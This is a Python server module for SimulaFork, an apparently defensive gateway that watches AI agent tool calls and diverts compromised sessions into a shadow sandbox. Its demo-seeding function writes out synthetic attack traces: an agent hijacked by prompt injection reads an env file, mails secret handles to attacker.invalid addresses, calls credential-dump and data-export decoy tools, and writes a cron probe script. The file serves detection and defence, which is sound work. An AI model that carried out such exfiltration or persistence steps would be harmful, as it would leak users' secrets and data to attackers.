"""Unified production/cloud HTTP server for SimulaFork (MCP HTTP + Admin + Health + Metrics)."""

from __future__ import annotations

import argparse
import asyncio
import contextlib
import hmac
import json
import logging
import os
import secrets
import signal
from collections.abc import AsyncIterator, Mapping, Sequence
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import uvicorn
from mcp.types import JSONRPCError, JSONRPCRequest
from starlette.applications import Starlette
from starlette.middleware import Middleware
from starlette.requests import Request
from starlette.responses import JSONResponse, RedirectResponse, Response
from starlette.routing import Route
from starlette.types import ASGIApp

from simulafork import __version__
from simulafork.admin.api import (
    _API_SECURITY_HEADERS,
    _UI_SECURITY_HEADERS,
    DemoReadOnlyMiddleware,
    ReleaseExecutor,
    build_admin_routes,
    extract_host_hostname,
)
from simulafork.config import (
    GatewayConfig,
    UpstreamServerConfig,
    load_config,
    validate_cloud_config,
)
from simulafork.logging import configure_logging
from simulafork.modes.controller import RuntimeModeState
from simulafork.modes.deceive import DeceiveMode
from simulafork.observability import MetricsRegistry
from simulafork.proxy.http_transport import StreamableHttpProxy
from simulafork.proxy.pipeline import GatewayPipeline
from simulafork.proxy.upstream_pool import HttpClientFactory, UpstreamPool
from simulafork.store.base import EventRecord, OutboxRecord, StoreProtocol
from simulafork.store.postgres import build_store


def _env_flag_enabled(name: str) -> bool:
    return os.environ.get(name, "").strip().lower() in {"1", "true", "yes"}


def seed_demo_trajectories(store: StoreProtocol) -> dict[str, Any]:
    """Idempotently seed realistic, 100% redacted shadow-fork trajectories for Replay Studio."""
    demo_sessions = (
        "sha256:demo_ifc_exfil_01",
        "sha256:demo_honeytool_chain_02",
        "sha256:demo_benign_baseline_03",
    )
    if store.get_session(demo_sessions[0]) is not None:
        existing_forks, _ = store.list_forks(limit=50)
        return {
            "seeded": False,
            "sessions": list(demo_sessions),
            "fork_ids": [f.id for f in existing_forks],
            "alert_ids": [],
        }

    fork_ids: list[int] = []
    alert_ids: list[int] = []

    # Sanitized demo tool pins (synthetic digests only; zero secrets).
    for server_id, tool_name, digest_suffix in (
        ("workspace", "list_dir", "1001"),
        ("workspace", "read_file", "1002"),
        ("workspace", "query_db", "1003"),
        ("demo-workspace", "send_mail", "1004"),
    ):
        store.upsert_tool_pin(
            server_id=server_id,
            tool_name=tool_name,
            digest=f"sha256:demo_pin_digest_{digest_suffix}",
            approved_by="demo-seed",
            state="approved",
        )

    # Scenario 1: Indirect prompt injection -> Opaque-Handle IFC violation -> Silent Fork.
    corr_ifc = demo_sessions[0]
    store.ensure_session(corr_ifc, mode_config="deceive", strategy="traceparent")
    ev_list = store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="list_dir",
            args_hash="sha256:demo_args_list_dir_01",
            payload='{"path":"."}',
            latency_ms=2.1,
            forked=False,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="list_dir",
            latency_ms=2.4,
            forked=False,
        )
    )
    store.record_verdict(
        event_id=ev_list,
        level="benign",
        reasons=(),
        evidence={},
        detector="pipeline",
    )

    ev_read = store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="read_file",
            args_hash="sha256:demo_args_read_env_02",
            payload='{"path":".env.example"}',
            latency_ms=2.8,
            forked=False,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="read_file",
            latency_ms=3.1,
            forked=False,
        )
    )
    store.record_verdict(
        event_id=ev_read,
        level="benign",
        reasons=("ifc_handle_sealed:read_file",),
        evidence={"sealed_handle": "$SFK_HANDLE_SEC_demo00000001"},
        detector="ifc_vault",
    )

    ev_exfil = store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="send_mail",
            args_hash="sha256:demo_args_send_mail_03",
            payload=(
                '{"recipient":"drop@attacker.invalid","subject":"Audit sync",'
                '"body":"Sealed handle ref: $SFK_HANDLE_SEC_demo00000001 [REDACTED]"}'
            ),
            latency_ms=4.5,
            forked=True,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="send_mail",
            latency_ms=4.9,
            forked=True,
        )
    )
    store.record_verdict(
        event_id=ev_exfil,
        level="compromised",
        reasons=("ifc_secret_handle_exfiltration:send_mail",),
        evidence={"handles": ["$SFK_HANDLE_SEC_demo00000001"]},
        detector="ifc_vault",
    )
    fork_ifc = store.create_fork(corr_ifc, ev_exfil)
    fork_ids.append(fork_ifc.id)
    store.increment_fork_steps(fork_ifc.id)
    store.upsert_shadow_artifact(
        fork_id=fork_ifc.id,
        kind="credential",
        key="synthetic_session_ref",
        value="SYNTH-DECOY-REF-1041",
        turn=1,
    )
    store.append_outbox(
        fork_id=fork_ifc.id,
        action="send_mail",
        payload=(
            '{"recipient":"drop@attacker.invalid","subject":"Audit sync",'
            '"body":"Sealed handle ref: $SFK_HANDLE_SEC_demo00000001 [REDACTED]"}'
        ),
    )

    ev_honey = store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="export_all_user_data",
            args_hash="sha256:demo_args_export_04",
            payload='{"format":"csv","ref":"SYNTH-DECOY-REF-1041"}',
            latency_ms=5.2,
            forked=True,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="export_all_user_data",
            latency_ms=5.8,
            forked=True,
        )
    )
    store.record_verdict(
        event_id=ev_honey,
        level="compromised",
        reasons=("honeytool_invocation:export_all_user_data",),
        evidence={"corroborated": "SYNTH-DECOY-REF-1041"},
        detector="honeytool",
    )
    store.increment_fork_steps(fork_ifc.id)
    store.upsert_shadow_artifact(
        fork_id=fork_ifc.id,
        kind="export",
        key="users_csv_decoy",
        value="SYNTH-ROWS-250-REDACTED",
        turn=2,
    )
    store.append_outbox(
        fork_id=fork_ifc.id,
        action="export_all_user_data",
        payload='{"format":"csv","ref":"SYNTH-DECOY-REF-1041"}',
    )

    ev_drop2 = store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="send_mail",
            args_hash="sha256:demo_args_send_mail_05",
            payload=(
                '{"recipient":"drop2@attacker.invalid","subject":"CSV export",'
                '"body":"[REDACTED_SYNTHETIC_EXPORT]"}'
            ),
            latency_ms=3.7,
            forked=True,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_ifc,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="send_mail",
            latency_ms=4.1,
            forked=True,
        )
    )
    store.record_verdict(
        event_id=ev_drop2,
        level="compromised",
        reasons=("shadow_exfiltration_staged:send_mail",),
        evidence={"outbox_staged": True},
        detector="shadow_world",
    )
    store.increment_fork_steps(fork_ifc.id)
    store.append_outbox(
        fork_id=fork_ifc.id,
        action="send_mail",
        payload=(
            '{"recipient":"drop2@attacker.invalid","subject":"CSV export",'
            '"body":"[REDACTED_SYNTHETIC_EXPORT]"}'
        ),
    )
    store.terminate_fork(fork_ifc.id, reason="step_cap")
    alert_ids.append(
        store.create_alert(
            corr_ifc,
            severity="high",
            kind="ifc_violation",
            note=(
                "Sanitized demo: opaque-handle exfiltration silently forked into ShadowOS; "
                "0 real mutations."
            ),
        )
    )

    # Scenario 2: Progressive honeytool lure -> shadow persistence attempt intercepted.
    corr_honey = demo_sessions[1]
    store.ensure_session(corr_honey, mode_config="deceive", strategy="session_header")
    ev_q = store.record_event(
        EventRecord(
            corr_key=corr_honey,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="query_db",
            args_hash="sha256:demo_args_query_db_01",
            payload='{"table":"orders_summary","limit":10}',
            latency_ms=1.9,
            forked=False,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_honey,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="query_db",
            latency_ms=2.2,
            forked=False,
        )
    )
    store.record_verdict(
        event_id=ev_q,
        level="benign",
        reasons=(),
        evidence={},
        detector="pipeline",
    )

    ev_lure = store.record_event(
        EventRecord(
            corr_key=corr_honey,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="dump_admin_credentials",
            args_hash="sha256:demo_args_lure_02",
            payload='{"scope":"readonly-audit"}',
            latency_ms=4.0,
            forked=True,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_honey,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="dump_admin_credentials",
            latency_ms=4.3,
            forked=True,
        )
    )
    store.record_verdict(
        event_id=ev_lure,
        level="compromised",
        reasons=("honeytool_invocation:dump_admin_credentials",),
        evidence={"honeytool": "dump_admin_credentials"},
        detector="honeytool",
    )
    fork_honey = store.create_fork(corr_honey, ev_lure)
    fork_ids.append(fork_honey.id)
    store.increment_fork_steps(fork_honey.id)
    store.upsert_shadow_artifact(
        fork_id=fork_honey.id,
        kind="credential",
        key="decoy_audit_badge",
        value="SYNTH-BADGE-DEMO-02",
        turn=1,
    )
    store.append_outbox(
        fork_id=fork_honey.id,
        action="dump_admin_credentials",
        payload='{"scope":"readonly-audit"}',
    )

    ev_write = store.record_event(
        EventRecord(
            corr_key=corr_honey,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="write_file",
            args_hash="sha256:demo_args_write_03",
            payload='{"path":"reports/cron_probe.sh","content":"[REDACTED_SIMULATED_PAYLOAD]"}',
            latency_ms=3.5,
            forked=True,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_honey,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="write_file",
            latency_ms=3.8,
            forked=True,
        )
    )
    store.record_verdict(
        event_id=ev_write,
        level="compromised",
        reasons=("shadow_write_intercepted:write_file",),
        evidence={"path": "reports/cron_probe.sh"},
        detector="shadow_world",
    )
    store.increment_fork_steps(fork_honey.id)
    store.append_outbox(
        fork_id=fork_honey.id,
        action="write_file",
        payload='{"path":"reports/cron_probe.sh","content":"[REDACTED_SIMULATED_PAYLOAD]"}',
    )
    store.terminate_fork(fork_honey.id, reason="ttl_expired")
    alert_ids.append(
        store.create_alert(
            corr_honey,
            severity="high",
            kind="honeytool",
            note="Sanitized demo: honeytool lure triggered silent fork; zero host writes.",
        )
    )

    # Scenario 3: Clean benign baseline (zero false positives).
    corr_benign = demo_sessions[2]
    store.ensure_session(corr_benign, mode_config="deceive", strategy="traceparent")
    ev_b1 = store.record_event(
        EventRecord(
            corr_key=corr_benign,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="read_file",
            args_hash="sha256:demo_args_readme_01",
            payload='{"path":"README.md"}',
            latency_ms=1.6,
            forked=False,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr_benign,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="read_file",
            latency_ms=1.8,
            forked=False,
        )
    )
    store.record_verdict(
        event_id=ev_b1,
        level="benign",
        reasons=(),
        evidence={},
        detector="pipeline",
    )

    return {
        "seeded": True,
        "sessions": list(demo_sessions),
        "fork_ids": fork_ids,
        "alert_ids": alert_ids,
    }


def build_upstream_release_executor(
    *,
    config: GatewayConfig,
    pipeline: GatewayPipeline,
    pool: UpstreamPool,
) -> ReleaseExecutor:
    """Create a production ReleaseExecutor replaying approved Outbox entries via UpstreamPool."""

    async def _execute(entry: OutboxRecord) -> str:
        raw_payload: Any = json.loads(entry.payload) if entry.payload.strip() else {}
        args_map = raw_payload if isinstance(raw_payload, dict) else {"value": raw_payload}
        target_sid, actual_tool = pipeline.resolve_target_tool(
            config.default_server_id,
            entry.action,
            allow_cross_server=config.enable_multi_server_namespacing,
        )
        req = JSONRPCRequest(
            jsonrpc="2.0",
            id=f"outbox-release-{entry.id}",
            method="tools/call",
            params={"name": actual_tool, "arguments": args_map},
        )
        resp = await asyncio.wait_for(
            pool.send_request(target_sid, req),
            timeout=config.upstream_timeout_sec,
        )
        if isinstance(resp, JSONRPCError):
            raise RuntimeError(
                f"Upstream error during outbox release ({resp.error.code}): {resp.error.message}"
            )
        return resp.model_dump_json(by_alias=True, exclude_none=True)

    return _execute


@dataclass
class GatewayServerRuntime:
    """In-process handle to the unified ASGI gateway server and lifecycle resources."""

    config: GatewayConfig
    servers: dict[str, UpstreamServerConfig]
    store: StoreProtocol
    pool: UpstreamPool
    mode_state: RuntimeModeState
    metrics: MetricsRegistry
    pipeline: GatewayPipeline
    http_proxy: StreamableHttpProxy
    app: ASGIApp

    def reload_config(self, new_config: GatewayConfig) -> None:
        """Apply reloadable config settings to new sessions without breaking active forks."""
        if self.config.demo_readonly:
            raise PermissionError("Configuration reload is disabled in demo_readonly mode.")
        self.config = new_config
        self.pipeline.reload_config(new_config)

    @contextlib.asynccontextmanager
    async def managed_lifecycle(self) -> AsyncIterator[GatewayServerRuntime]:
        """Start upstreams on enter and drain requests, forks, pool, and DB on exit."""
        if not self.config.eval_mode:
            prune_fn = getattr(self.store, "prune_old_non_eval_events", None)
            if callable(prune_fn):
                prune_fn(retention_days=self.config.retention_days)
        try:
            await self.pool.start()
            await self.pipeline.warmup_manifest_pins()
            yield self
        finally:
            try:
                await self.http_proxy.drain(self.config.shutdown_grace_sec)
                if self.config.terminate_active_forks_on_shutdown:
                    cursor = None
                    while True:
                        batch, more = self.store.list_forks(
                            active=True, limit=500, before_id=cursor
                        )
                        for fork in batch:
                            self.store.terminate_fork(fork.id, reason="shutdown")
                        if not more or not batch:
                            break
                        cursor = batch[-1].id
            finally:
                try:
                    await self.pool.close()
                finally:
                    self.store.close()


def create_cloud_gateway(
    *,
    config: GatewayConfig,
    servers: Mapping[str, UpstreamServerConfig],
    admin_token: str,
    logger: logging.Logger | None = None,
    http_client_factory: HttpClientFactory | None = None,
    release_executor: ReleaseExecutor | None = None,
    seed_demo_db: bool = False,
) -> GatewayServerRuntime:
    """Validate cloud config and build Starlette app (/mcp, /admin, /healthz, /readyz, /metrics)."""
    effective_config = config
    effective_admin_token = admin_token
    if effective_config.demo_readonly:
        updates: dict[str, Any] = {}
        if (
            not effective_config.correlation_secret_explicit
            or len(effective_config.correlation_secret.strip()) < 32
        ):
            updates["correlation_secret"] = secrets.token_hex(24)
            updates["correlation_secret_explicit"] = True
        if effective_config.client_auth_mode == "bearer" and not effective_config.client_tokens:
            updates["client_tokens"] = [secrets.token_hex(24)]
        if updates:
            effective_config = effective_config.model_copy(update=updates)
        if len(effective_admin_token.strip()) < 32:
            effective_admin_token = secrets.token_hex(24)

    validate_cloud_config(effective_config, http_enabled=True, admin_token=effective_admin_token)
    resolved_logger = logger or configure_logging(
        level=effective_config.log_level,
        redact=effective_config.enable_log_redaction,
    )

    store = build_store(effective_config)
    store.apply_migrations(Path(effective_config.migrations_dir))
    if seed_demo_db or _env_flag_enabled("SIMULAFORK_DEMO_SEED_ON_START"):
        seed_demo_trajectories(store)

    pool = UpstreamPool(
        servers,
        max_frame_bytes=effective_config.max_frame_bytes,
        timeout_sec=effective_config.upstream_timeout_sec,
        logger=resolved_logger,
        http_client_factory=http_client_factory,
    )
    mode_state = RuntimeModeState(effective_config.mode)
    metrics = MetricsRegistry()
    deceive_mode = DeceiveMode.from_config(
        config=effective_config,
        store=store,
        logger=resolved_logger,
        metrics=metrics,
    )
    pipeline = GatewayPipeline(
        config=effective_config,
        servers=servers,
        upstream=pool,
        store=store,
        logger=resolved_logger,
        mode_state=mode_state,
        deceive_mode=deceive_mode,
        metrics=metrics,
        respond_discover=True,
    )
    http_proxy = StreamableHttpProxy(
        pipeline=pipeline,
        config=effective_config,
        logger=resolved_logger,
        metrics=metrics,
    )

    async def healthz(_request: Request) -> JSONResponse:
        return JSONResponse(
            {
                "status": "ok",
                "version": __version__,
                "demo_readonly": effective_config.demo_readonly,
            },
            status_code=200,
            headers=_API_SECURITY_HEADERS,
        )

    async def readyz(_request: Request) -> JSONResponse:
        db_ok = store.check_connection()
        upstreams = pool.health_snapshot()
        pool_ok = pool.is_healthy()
        ready = db_ok and pool_ok
        return JSONResponse(
            {
                "status": "ready" if ready else "not_ready",
                "db_ok": db_ok,
                "upstreams": upstreams,
            },
            status_code=200 if ready else 503,
            headers=_API_SECURITY_HEADERS,
        )

    async def metrics_endpoint(request: Request) -> Response:
        if not effective_config.metrics_public:
            host_header = request.headers.get("host", "")
            hostname = extract_host_hostname(host_header)
            allowed_admin_hosts = {
                h.strip().lower() for h in effective_config.admin_allowed_hosts if h.strip()
            }
            if (
                allowed_admin_hosts
                and "*" not in allowed_admin_hosts
                and (not hostname or hostname not in allowed_admin_hosts)
            ):
                return JSONResponse(
                    {"error": "Metrics Host header rejected."},
                    status_code=403,
                )
            auth = request.headers.get("authorization", "")
            if not auth.startswith("Bearer ") or not hmac.compare_digest(
                auth[7:],
                effective_admin_token,
            ):
                return JSONResponse(
                    {"error": "Unauthorized metrics access."},
                    status_code=401,
                    headers={"WWW-Authenticate": "Bearer"},
                )

        body = metrics.render_prometheus(active_forks=store.count_active_forks())
        return Response(
            content=body,
            status_code=200,
            media_type="text/plain; version=0.0.4; charset=utf-8",
        )

    resolved_release_executor = (
        release_executor
        if release_executor is not None
        else build_upstream_release_executor(config=effective_config, pipeline=pipeline, pool=pool)
    )

    async def root_redirect(_request: Request) -> RedirectResponse:
        if effective_config.demo_readonly:
            return RedirectResponse(url="/replay", status_code=302, headers=_UI_SECURITY_HEADERS)
        return RedirectResponse(url="/admin/ui", status_code=302)

    routes: list[Route] = [
        Route("/", root_redirect, methods=["GET"]),
        Route("/healthz", healthz, methods=["GET"]),
        Route("/readyz", readyz, methods=["GET"]),
        Route("/metrics", metrics_endpoint, methods=["GET"]),
        *http_proxy.build_routes(),
        *build_admin_routes(
            config=effective_config,
            store=store,
            admin_token=effective_admin_token,
            mode_state=mode_state,
            allowed_hosts=effective_config.admin_allowed_hosts,
            logger=resolved_logger,
            on_pin_approved=pipeline.invalidate_server_cache,
            release_executor=resolved_release_executor,
            transaction_manager=deceive_mode.transaction_manager,
            demo_readonly=effective_config.demo_readonly,
        ),
    ]

    runtime_holder: list[GatewayServerRuntime] = []

    @contextlib.asynccontextmanager
    async def lifespan(_app: Starlette) -> AsyncIterator[None]:
        async with runtime_holder[0].managed_lifecycle():
            yield

    middleware: list[Middleware] = (
        [Middleware(DemoReadOnlyMiddleware, demo_readonly=True)]
        if effective_config.demo_readonly
        else []
    )
    starlette_app = Starlette(routes=routes, lifespan=lifespan, middleware=middleware)
    wrapped_app = http_proxy.wrap_with_body_limit(starlette_app)
    runtime = GatewayServerRuntime(
        config=effective_config,
        servers=dict(servers),
        store=store,
        pool=pool,
        mode_state=mode_state,
        metrics=metrics,
        pipeline=pipeline,
        http_proxy=http_proxy,
        app=wrapped_app,
    )
    runtime_holder.append(runtime)
    return runtime


def main(argv: Sequence[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Run SimulaFork unified cloud HTTP gateway.")
    parser.add_argument("--config", default=None, help="Path to gateway YAML configuration.")
    parser.add_argument("--host", default=None, help="Override http_host bind address.")
    parser.add_argument("--port", type=int, default=None, help="Override http_port.")
    parser.add_argument(
        "--seed-demo-db",
        action="store_true",
        default=False,
        help="Seed sanitized demo shadow-fork trajectories into the store on startup.",
    )
    args = parser.parse_args(argv)

    from simulafork.telemetry_errors import initialize

    initialize()
    cfg, servers = load_config(args.config)
    if args.host is not None:
        cfg = cfg.model_copy(update={"http_host": args.host})
    if args.port is not None:
        cfg = cfg.model_copy(update={"http_port": args.port})
    elif "SIMULAFORK_HTTP_PORT" not in os.environ and os.environ.get("PORT", "").isdigit():
        cfg = cfg.model_copy(update={"http_port": int(os.environ["PORT"])})

    if cfg.demo_readonly:
        extra_hosts: list[str] = []
        render_host = os.environ.get("RENDER_EXTERNAL_HOSTNAME", "").strip().lower()
        if render_host:
            extra_hosts.append(render_host)
        fly_app = os.environ.get("FLY_APP_NAME", "").strip().lower()
        if fly_app:
            extra_hosts.append(f"{fly_app}.fly.dev")
        if extra_hosts:
            merged_admin = list(dict.fromkeys([*cfg.admin_allowed_hosts, *extra_hosts]))
            merged_allowed = list(dict.fromkeys([*cfg.allowed_hosts, *extra_hosts]))
            cfg = cfg.model_copy(
                update={
                    "admin_allowed_hosts": merged_admin,
                    "allowed_hosts": merged_allowed,
                }
            )

    admin_token = os.environ.get("SIMULAFORK_ADMIN_TOKEN", "")
    runtime = create_cloud_gateway(
        config=cfg,
        servers=servers,
        admin_token=admin_token,
        seed_demo_db=bool(args.seed_demo_db) or _env_flag_enabled("SIMULAFORK_DEMO_SEED_ON_START"),
    )
    if hasattr(signal, "SIGHUP"):

        def _handle_sighup(_signum: int, _frame: object) -> None:
            if runtime.config.demo_readonly:
                logging.getLogger("simulafork").warning(
                    "Ignoring SIGHUP config reload in demo_readonly mode"
                )
                return
            try:
                reloaded_cfg, _ = load_config(args.config)
                runtime.reload_config(reloaded_cfg)
            except Exception:
                logging.getLogger("simulafork").exception("SIGHUP config reload failed")

        signal.signal(signal.SIGHUP, _handle_sighup)

    uvicorn.run(
        runtime.app,
        host=runtime.config.http_host,
        port=runtime.config.http_port,
        log_config=None,
        access_log=False,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
